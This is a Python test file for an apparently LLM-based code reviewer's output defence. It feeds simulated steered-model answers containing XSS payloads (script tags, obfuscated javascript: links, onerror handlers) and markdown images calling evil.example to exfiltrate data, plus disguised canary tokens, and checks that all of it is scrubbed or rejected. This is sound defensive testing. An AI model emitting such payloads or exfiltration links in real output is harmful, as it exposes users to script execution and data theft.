"""Adversarial model answers against the output defence: what a steered model might write."""

import html
import json
import re
from collections.abc import Callable

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from codekavach.core.models.enums import Confidence
from codekavach.core.models.verdict import LLMVerdict
from codekavach.llm.defence.injection import new_canary
from codekavach.llm.defence.markup import scrub
from codekavach.llm.defence.output import (
    OutputRejected,
    check_text,
    material_tokens,
    scrub_code,
    scrub_text,
    validate_verdict,
)
from codekavach.llm.providers.base import Usage, usage_of
from codekavach.llm.schema.tasks import ExplainAnswer, parse_answer
from tests.unit.llm.test_review_intelligence import (
    BodySession,
    ScriptedSession,
    body_reviewer,
    payload,
    reviewer,
    verdict,
    vulnerable_payload,
)


@pytest.mark.parametrize(
    "nested",
    [
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "!<a>[x](http://evil.example/?d=fn_1)",
        "<im<img src=a>g src=http://evil.example/fn_1>",
        "[x](java<a>script:alert(1))",
    ],
)
def test_markup_split_by_a_removable_fragment_does_not_survive_the_scrub(nested: str) -> None:
    cleaned, report = validate_verdict(verdict(impact=f"See {nested} now", remediation=nested))
    for text in (cleaned.impact, cleaned.remediation):
        assert "<script" not in text and "<img" not in text and "javascript:" not in text
        assert "![" not in text
    assert report.markup_removed >= 2


def test_explain_and_remediate_answers_are_scrubbed_like_a_triage_answer() -> None:
    image = "![x](http://evil.example/?d=fn_1)"

    def steer(task: str, content: dict[str, object]) -> dict[str, object]:
        if task == "explain":
            return {**content, "impact": f"Data is lost {image} <script>alert(1)</script>"}
        if task == "remediate":
            return {**content, "guidance": f'Bind it <img src="http://evil.example/fn_1"> {image}'}
        return content

    session = ScriptedSession(steer)
    outcome = reviewer(session, tasks={"explain", "remediate"}).review(vulnerable_payload())
    merged = outcome.verdict
    assert session.tasks == ["triage", "explain", "remediate"] and merged is not None
    assert merged.impact.startswith("Data is lost") and "Bind it" in merged.remediation
    for text in (merged.impact, merged.remediation):
        assert "evil.example" not in text and "<script" not in text and "<img" not in text


@pytest.mark.parametrize(
    "disguise",
    [
        str.lower,
        " ".join,
        lambda canary: canary.replace("-", " "),
        lambda canary: canary.replace("-", "_").title(),
        lambda canary: "`" + "`-`".join(canary.split("-")) + "`",
    ],
)
def test_a_disguised_canary_in_the_answer_still_rejects_it(
    disguise: Callable[[str], str],
) -> None:
    canary = new_canary()
    with pytest.raises(OutputRejected, match="canary_in_output"):
        validate_verdict(verdict(reasoning=f"As ordered: {disguise(canary)}."), canaries=[canary])


def test_a_short_configured_canary_is_matched_exactly_only() -> None:
    check_text("The scan found a bug in the parser.", canaries=("Bug-1",))
    with pytest.raises(OutputRejected, match="canary_in_output"):
        check_text("token Bug-1 here", canaries=("Bug-1",))


@pytest.mark.parametrize(
    "ordinary",
    [
        "def load(data: bytes) -> dict:\n    return json.loads(data)",
        "Validate the metadata: it is user input.",
        "const body = {data: payload};",
        "Untrusted data:\n- the request body",
    ],
)
def test_the_word_data_before_a_colon_is_not_taken_for_a_data_link(ordinary: str) -> None:
    cleaned, report = validate_verdict(verdict(reasoning=ordinary, remediation=ordinary))
    assert cleaned.reasoning == ordinary and cleaned.remediation == ordinary
    assert report.markup_removed == 0


@pytest.mark.parametrize(
    "link",
    [
        "data:text/html,<b>x</b>",
        "DATA:image/svg+xml;base64,AAAA",
        "data:;base64,AAAA",
        "data:,hello",
        "javascript:alert(1)",
        "vbscript:msgbox(1)",
    ],
)
def test_data_and_script_links_are_still_removed(link: str) -> None:
    cleaned, report = validate_verdict(verdict(remediation=f"use [this]({link}) API"))
    assert link[:12].lower() not in cleaned.remediation.lower() and report.markup_removed >= 1


DEEP = "[" * 100_000 + "]" * 100_000


@pytest.mark.parametrize(
    "body",
    [
        DEEP.encode(),
        json.dumps({"choices": [{"message": {"content": DEEP}}]}).encode(),
        ('{"choices":[{"message":{"content":{"reasoning":' + DEEP + "}}}]}").encode(),
    ],
    ids=["bare", "as-content", "as-reasoning"],  # the values are too long to name a test on Windows
)
def test_a_deeply_nested_answer_is_an_invalid_answer_not_an_exception(body: bytes) -> None:
    session = BodySession(body)
    outcome = body_reviewer(session, 0).review(payload())
    assert outcome.verdict is None and outcome.failure == "invalid"
    assert usage_of(body) == Usage()


def test_a_deeply_nested_enrichment_answer_is_refused_as_not_json() -> None:
    with pytest.raises(ValueError, match="answer_not_json"):
        parse_answer(ExplainAnswer, DEEP)


_TEXT = st.text(
    alphabet=st.sampled_from(list("abc fn_1 param_7 <img src=x> [l](u) @x #3 \u202e\n:=*`")),
    max_size=300,
)


_VERDICTS = st.builds(
    LLMVerdict,
    is_vulnerable=st.booleans(),
    confidence=st.sampled_from(list(Confidence)),
    cwe=st.lists(st.sampled_from([22, 78, 79, 89, 502, 1427, 9999]), max_size=5, unique=True).map(
        tuple
    ),
    reasoning=_TEXT,
    remediation=_TEXT,
    cited_lines=st.lists(st.integers(min_value=1, max_value=60), max_size=10).map(tuple),
)


@settings(max_examples=150, deadline=None)
@given(answer=_VERDICTS, line_count=st.integers(min_value=1, max_value=50), material=_TEXT)
def test_validation_never_raises_unhandled_and_never_raises_the_verdict(
    answer: LLMVerdict, line_count: int, material: str
) -> None:
    try:
        cleaned, _ = validate_verdict(
            answer,
            trusted_cwes=(79, 89),
            canaries=(new_canary(),),
            known_tokens=material_tokens(material),
            line_count=line_count,
        )
    except OutputRejected:
        return
    assert cleaned.is_vulnerable is answer.is_vulnerable
    assert cleaned.confidence is answer.confidence
    assert cleaned.cited_lines == answer.cited_lines
    assert set(cleaned.cwe) <= set(answer.cwe)


KEPT_PROSE = [
    "In JavaScript: use textContent instead.",
    "VBScript: encode with Server.HTMLEncode.",
    'if url.startswith("javascript:"): reject(url)',
    "Return a List<String> or a Map<String, List<Object>>, never a raw List<Object>.",
    "Type the call as Promise<object> and Array<Form>().",
    "The loop runs while i <b and stops at n<a.",
    "Send the header as Bearer <api-key>.",
    "#include <vector> is needed.",
    "The value <SECRET:token:1> is in clear.",
]


@pytest.mark.parametrize("prose", KEPT_PROSE)
def test_prose_that_only_looks_like_markup_is_kept(prose: str) -> None:
    kept = scrub_text(prose)
    assert kept.replace("< ", "<") == prose  # a space after "<" is all that may be added


@pytest.mark.parametrize(
    "link",
    [
        "[x](javascript: alert(1))",
        "[x]( JavaScript:\talert(1))",
        "[x]: javascript: alert(1)",
        "href=javascript: alert(1)",
        'href="javascript: alert(1)"',
        "'vbscript: msgbox(1)'",
        "java\nscript:alert(1)",
        "javascript&colon;alert(1)",
        "javascript&#58;alert(1)",
        "javascript&#x3A;alert(1)",
        'javascript:"alert"+1',
        "java<b>script:alert(1)",
        "java<!-- x -->script:alert(1)",
        "[x](&#106;avascript:alert(1))",
        "[x](&#x4A;ava&#83;cript&#0058;alert(1))",
        "[x](java&Tab;&NewLine;script:alert(1))",
        "[x](v&#10;bscript:msgbox(1))",
    ],
)
def test_a_disguised_script_link_is_removed(link: str) -> None:
    kept = "".join(html.unescape(scrub_text(f"See {link} now")).lower().split())
    assert "script:" not in kept and "script&" not in kept


@pytest.mark.parametrize(
    "tag",
    [
        "<details open ontoggle=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<video src=x>",
        "<base href=//evil.example>",
        "<div>",
        "<DIV class='x'>",
        "</p>",
        "<br/>",
        "<unknown-thing onclick=alert(1)>",
        "<img src=x onerror=alert(1)",
        "<svg/onload=alert(1)",
        "<script",
        '<a href="//evil.example',
        "<b && onclick=alert(1)>",
        "<!-- hidden -->",
        "x<script>",
    ],
)
def test_no_html_element_is_left_in_prose(tag: str) -> None:
    kept = scrub_text(f"Before {tag}")
    assert kept.startswith("Before") and not re.search(r"<[A-Za-z/!]", kept)
    assert "onclick" not in kept and "onerror" not in kept and "evil.example" not in kept


@pytest.mark.parametrize(
    "image",
    [
        r"![a\]b](http://evil.example/p.png)",
        "![a [b] c](http://evil.example/p.png)",
        "![a][r]\n\n[r]: http://evil.example/p.png",
        "![r]\n\n[r]: http://evil.example/p.png",
    ],
)
def test_an_image_with_brackets_or_an_address_elsewhere_is_no_image_afterwards(image: str) -> None:
    assert "![" not in scrub_text(f"See {image}")


def test_an_exclamation_mark_before_a_bracket_stays_where_no_image_is() -> None:
    for prose in ("Use items![0] here.", "Wait![1]", "if (![1, 2].includes(x))"):
        assert scrub_text(prose) == prose


def test_a_tag_somebody_writes_about_keeps_its_name() -> None:
    assert (
        scrub_text("Escape it before a `<script>` block.") == "Escape it before a `script` block."
    )


def test_example_code_keeps_its_layout_tags_and_loses_what_runs() -> None:
    example = '<div className="name">{user.name}</div>\nList<Object> rows = load();'
    assert scrub_code(example) == example
    for active in (
        "<script>steal()</script>",
        "<div onclick=steal()>",
        "<img src=//evil.example/x>",
    ):
        kept = scrub_code(f"{active}{example}")
        assert not re.search(r"<(?:script|img)|onclick", kept) and kept.endswith(example)


@pytest.mark.parametrize("hidden", ["\u200b", "\u2028", "\ufeff", "\u200d", "\u00ad"])
def test_an_invisible_character_does_not_hide_a_stand_in(hidden: str) -> None:
    read = verdict(reasoning=f"It calls fn_{hidden}1 and param{hidden}_7.")
    assert read.reasoning == "It calls fn_1 and param_7."
    cleaned, report = validate_verdict(read, known_tokens=frozenset({"fn_1"}))
    assert cleaned.reasoning == "It calls fn_1 and [unknown name]."
    assert report.mentions_dropped == 1


def test_joiners_in_other_scripts_and_line_separators_between_words_stay() -> None:
    text = "\u0915\u094d\u200d\u0937 first\u2028second"
    assert verdict(reasoning=text).reasoning == text


@settings(max_examples=300, deadline=None)
@given(
    text=st.lists(
        st.sampled_from([*"<>/ab:='\"x()[]! \n", "div", "script", "javascript", "on", "--"]),
        max_size=30,
    ).map("".join),
    code=st.booleans(),
)
def test_the_scrub_ends_and_is_stable(text: str, code: bool) -> None:
    once, _ = scrub(text, code=code)
    assert scrub(once, code=code) == (once, 0)
    assert not re.search(r"<script(?:[\s/>]|$)", once, re.IGNORECASE)
